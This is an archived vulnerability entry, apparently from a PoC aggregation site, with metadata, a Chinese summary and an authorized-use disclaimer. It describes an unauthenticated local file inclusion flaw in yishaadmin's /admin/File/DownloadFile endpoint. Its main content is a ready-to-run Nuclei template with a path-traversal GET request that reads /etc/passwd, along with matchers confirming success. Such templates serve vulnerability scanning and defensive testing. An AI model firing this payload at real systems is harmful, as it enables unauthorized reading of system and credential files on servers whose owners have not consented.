---
title: 'yishaadmin-lfi: yishaadmin - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: yishaadmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yishaadmin-lfi.yaml
biupoc_url: https://poc.biu.life/ti/vFwmJVwYSgvsYcSp-OcQ5ER8m9h7-jYl5lzKJMS7CHq1tF4F248beSZiZGgg8LU_lq3Y-HgFoQ4QsXEC7sqFZUc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/yishaadmin-lfi.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.5
---

# yishaadmin-lfi: yishaadmin - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vFwmJVwYSgvsYcSp-OcQ5ER8m9h7-jYl5lzKJMS7CHq1tF4F248beSZiZGgg8LU_lq3Y-HgFoQ4QsXEC7sqFZUc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yishaadmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

yishaadmin is vulnerable to local file inclusion via the "/admin/File/DownloadFile" endpoint and allows files to be downloaded, read or deleted without any authentication.

## PoC

```yaml
id: yishaadmin-lfi

info:
  name: yishaadmin - Local File Inclusion
  author: Evan Rubinstein
  severity: high
  description: yishaadmin is vulnerable to local file inclusion via the "/admin/File/DownloadFile" endpoint and allows files to be downloaded, read or deleted without any authentication.
  reference:
    - https://huntr.dev/bounties/2acdd87a-12bd-4ce4-994b-0081eb908128/
    - https://github.com/liukuo362573/YiShaAdmin/blob/master/YiSha.Util/YiSha.Util/FileHelper.cs#L181-L186
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,yishaadmin,huntr,vuln

http:
  - raw:
      - |
        GET /admin/File/DownloadFile?filePath=wwwroot/..././/..././/..././/..././/..././/..././/..././/..././etc/passwd&delete=0 HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a0046304402200545bf7a7e2c998cfd6b2a20c6caab48c12df555883bde331b0e18e579b3c0970220625d3c729cb91fa7534e139bfa440bd42352b003572aa00f9398443234ab2e43:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yishaadmin-lfi-yishaadmin-local-file-inclusion.yaml`](../../pocs/2025/2025_yishaadmin-lfi-yishaadmin-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yishaadmin-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/yishaadmin-lfi.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.5
